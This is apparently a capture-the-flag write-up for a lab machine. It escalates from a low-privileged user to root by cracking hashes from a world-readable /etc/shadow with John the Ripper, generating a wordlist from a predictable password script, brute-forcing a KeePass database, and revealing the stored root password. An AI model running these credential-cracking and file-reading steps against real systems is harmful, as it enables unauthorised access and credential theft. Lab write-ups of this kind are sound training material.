* **Difficulty**: Hard
* **Categories**: Weak File Permissions; Password Cracking
* **Description**: An exploit chain featuring password cracking and lateral movement from a low-privileged user to root.
* **Author**: malwaredetective

When enumerating the host, we discover that the target running a vulnerable configuration of `/etc/shadow` and that it's world-readable. 

```
hacker@root-crawler-level-2:~$ ls -la /etc/shadow
-rw-r--r-- 1 root shadow 916 Jun 22 20:02 /etc/shadow
```

```
hacker@root-crawler-level-2:~$ cat /etc/shadow
root:$y$j9T$iaG1w6xWSvYBjEaYUTsrK.$hgPkMtE4Nw79d55uT/kNhPWzhDT6TKNwQK9B82Psp70:20261:0:99999:7:::
daemon:*:20237:0:99999:7:::
bin:*:20237:0:99999:7:::
sys:*:20237:0:99999:7:::
sync:*:20237:0:99999:7:::
games:*:20237:0:99999:7:::
man:*:20237:0:99999:7:::
lp:*:20237:0:99999:7:::
mail:*:20237:0:99999:7:::
news:*:20237:0:99999:7:::
uucp:*:20237:0:99999:7:::
proxy:*:20237:0:99999:7:::
www-data:*:20237:0:99999:7:::
backup:*:20237:0:99999:7:::
list:*:20237:0:99999:7:::
irc:*:20237:0:99999:7:::
_apt:*:20237:0:99999:7:::
nobody:*:20237:0:99999:7:::
ubuntu:!:20237:0:99999:7:::
systemd-network:!*:20256::::::
systemd-timesync:!*:20256::::::
messagebus:!:20256::::::
systemd-resolve:!*:20256::::::
sshd:!:20256::::::
hacker:$y$j9T$k/MZM125KupnP3wEUD2YJ0$WdzGLy8/.GwzVBmuJ.nB7EP9fvpGX2sTFFbgZYB1d94:20256:0:99999:7:::
shadowbyte:$y$j9T$3dTcKC3V4TrGBHP7GalV50$7.pZJvtzdll2GwzQjpVcBz8YlxPqDbvgruEviRoHcx3:20261:0:99999:7:::
```

This reveals the password hash for both the root user and another user on the host. The hashes are in a **yescrypt** format. This is the default password hashing algorithm used in modern Linux distributions and is harder to crack than older algorithms. 

As far as I know `hashcat`, a well known password cracking tool that you may be familiar with, does not support this algorithm and we need to use JohnTheRipper. This post from Chris Elgee https://x.com/chriselgee)https://x.com/chriselgee/status/1846229648448926047?lang=en give us the proper command: `john shadow.hash --format=crypt`.

You will need to extract the hashes and move them to another host to perform the password cracked. I copied them over to a text file within a Virtual Machine I had running Kali Linux. 

```
┌──(kali㉿kali)-[~/Documents/root-crawler]
└─$ cat shadow.hash
$y$j9T$iaG1w6xWSvYBjEaYUTsrK.$hgPkMtE4Nw79d55uT/kNhPWzhDT6TKNwQK9B82Psp70
$y$j9T$3dTcKC3V4TrGBHP7GalV50$7.pZJvtzdll2GwzQjpVcBz8YlxPqDbvgruEviRoHcx3
```

To attempt to crack the passwords, run `john -w=/usr/share/wordlists/rockyou.txt shadow.hash --format=crypt`. For reference, I was running the default version of john that ships with Kali Linux: `john the Ripper 1.9.0-jumbo-1+bleeding-aec1328d6c`.

Eventually, you should be able to obtain the credentials `shadowbyte:blackdragon` by cracking the password hash to shadowbyte's account. For now, the root accounts password does not appear to be crackable. 

Pivoting back to the challenge, we can use `su shadowbyte` to stitch accounts and re-start our enumeration process. We discover a lot of interesting files within our home directory. 

```
shadowbyte@root-crawler-level-2:~$ ls -la
total 44
drwxr-x--- 1 shadowbyte shadowbyte 4096 Jun 22 20:02 .
drwxr-xr-x 1 root       root       4096 Jun 22 20:02 ..
-rw------- 1 shadowbyte shadowbyte  325 Jun 22 20:02 .bash_history
-rw-r--r-- 1 shadowbyte shadowbyte  220 Mar 31  2024 .bash_logout
-rw-r--r-- 1 shadowbyte shadowbyte 3771 Mar 31  2024 .bashrc
-rw-r--r-- 1 shadowbyte shadowbyte  807 Mar 31  2024 .profile
-rw-r--r-- 1 shadowbyte shadowbyte 2215 Jun  7 11:27 Database.kdbx
-rwxr-xr-x 1 shadowbyte shadowbyte 4770 Jun 22 20:02 lockpop.py
-rwxr-xr-x 1 shadowbyte shadowbyte  394 Jun 22 20:02 password-generator.py
```

To start, we review our `.bash_history` file to get some context about the users recent actions. 

```
shadowbyte@root-crawler-level-2:~$ cat .bash_history
scp shadowbyte@FILE01:/mnt/Share/password-generator.py .
python3 ./password-generator.py
keepassxc-cli db-create --set-password Database.kdbx
keepassxc-cli add -u root -p
keepassxc-cli open Database.kdbx
keepassxc-cli show Database.kdbx root-crawler-level-2
scp shadowbyte@FILE01:/mnt/Share/lockpop.py .
python3 ./lockpop.py
```

Based on the commands recently executed, it looks like this user recently stored the `root` users credentials within a local KeePass database. The database is password protected, and it looks like they might have used a script to generate the password.

We can confirm this by attempting to open the database and verifying that our current users credentials `blackdragon` do not work. 

```
shadowbyte@root-crawler-level-2:~$ keepassxc-cli open Database.kdbx
Enter password to unlock Database.kdbx:
Error while reading the database: Invalid credentials were provided, please try again.
If this reoccurs, then your database file may be corrupt. (HMAC mismatch)
```

The `password-generator.py` script appears to generate a password using a predicable formula. We can create another script to generate a unique wordlist containing all of the potential passwords. 

```python
#!/usr/bin/python3
import random

nouns = [
    "botnet", "dragon", "raven", "shell", "rootkit"
]
hacker_words = [
    "pwn", "exploit", "ghost", "worm", "overflow"
]

def main():
    noun = random.choice(nouns)
    hacker = random.choice(hacker_words)
    num = random.randint(0, 9)
    password = f"{noun.capitalize()}{hacker}{num}"
    print(password)

if __name__ == "__main__":
    main()
```

There are multiple ways to solve this specific part of the challenge, but here is a script I created to loop through the potential passwords and output a text file named `passwords.txt`.

```python
#!/usr/bin/python3
import random

nouns = [
    "botnet", "dragon", "raven", "shell", "rootkit"
]
hacker_words = [
    "pwn", "exploit", "ghost", "worm", "overflow"
]

def main():
    passwords = []
    for noun in nouns:
        first_word = noun.capitalize()
        for hacker in hacker_words:
            second_word = hacker
            for num in  range(10):
                number = num
                password = first_word + second_word + str(number)
                passwords.append(password)
    with open("passwords.txt", "w") as file:
        for password in passwords:
            file.write(f"{password}\n")

if __name__ == "__main__":
    main()
```

Now with a list of potential passwords and the KeePass database file, our next task is cracking the KeePass database. Normally I would solve challenges like this by downloaded the database to another host and running tools like `keepass2john` to obtain a password hash that we could attempt to crack, but this challenge offers an alternative solution. 

The file `lockpop.py` is a brute-force tool for cracking KeePass `.kdbx` databases using a password wordlist. 

```
shadowbyte@root-crawler-level-2:~$ python3 lockpop.py
usage: lockpop.py [-h] -d DATABASE -w WORDLIST [-k KEYFILE] [-o] [-f OUTFILE] [-t THREADS]
lockpop.py: error: the following arguments are required: -d/--database, -w/--wordlist
```

```
shadowbyte@root-crawler-level-2:~$ python3 lockpop.py -d Database.kdbx -w passwords.txt
Starting lockpop...
Database file : Database.kdbx
Wordlist      : passwords.txt
Threads used  : 8


Brute-force finished.
Passwords tried : 39
Time taken      : 8.48 seconds

Password found: Botnetworm8
```

Now we can open the KeePass database using the password: `Botnetworm8`. We can use `keepassxc-cli open Database.kdbx` to open an interactive shell. Then use `ls` to enumerate the database. We discover the `root-crawler-level-2` credentials we identified earlier within the `.bash_history` commands.

```
shadowbyte@root-crawler-level-2:~$ keepassxc-cli open Database.kdbx
Enter password to unlock Database.kdbx:
```

```
ShadowByte-KeePass-DB> ls
General/
Windows/
Network/
Internet/
eMail/
Homebanking/
Recycle Bin/
```

```
ShadowByte-KeePass-DB> ls General
root-crawler-level-2
```

We can use the `show` command to view credentials, however when doing this, the password is still not listed. 

```
ShadowByte-KeePass-DB> show root-crawler-level-2
Title: root-crawler-level-2
UserName: root
Password: PROTECTED
URL:
Notes:
Uuid: {60fcabc1-70c1-494a-bc37-09b4cc2d04cf}
Tags:
```

Reviewing the help menu for show tells us that the `-s` flag needs to be appended to show protected attributes in clear text. 

```
ShadowByte-KeePass-DB> help show
Usage: keepassxc-cli show [options] database entry
Show an entry's information.

Options:
  -q, --quiet                    Silence password prompt and other secondary
                                 outputs.
  -k, --key-file <path>          Key file of the database.
  --no-password                  Deactivate password key for the database.
  -y, --yubikey <slot[:serial]>  Yubikey slot and optional serial used to
                                 access the database (e.g., 1:7370001).
  -t, --totp                     Show the entry's current TOTP.
  -a, --attributes <attribute>   Names of the attributes to show. This option
                                 can be specified more than once, with each
                                 attribute shown one-per-line in the given
                                 order. If no attributes are specified, a
                                 summary of the default attributes is given.
  -s, --show-protected           Show the protected attributes in clear text.
  --all                          Show all the attributes of the entry.
  --show-attachments             Show the attachments of the entry.
  -h, --help                     Display this help.

Arguments:
  database                       Path of the database.
  entry                          Name of the entry to show.
```

```
ShadowByte-KeePass-DB> show root-crawler-level-2 -s
Title: root-crawler-level-2
UserName: root
Password: no1canH@CKmy5h@dow
URL:
Notes:
Uuid: {60fcabc1-70c1-494a-bc37-09b4cc2d04cf}
Tags:
```

We have now obtained the credentials `root:no1canH@CKmy5h@dow` We can use these credentials to successfully pivot to the root account!

```
shadowbyte@root-crawler-level-2:~$ su root
Password:
root@root-crawler-level-2:/home/shadowbyte# id
uid=0(root) gid=0(root) groups=0(root)
```



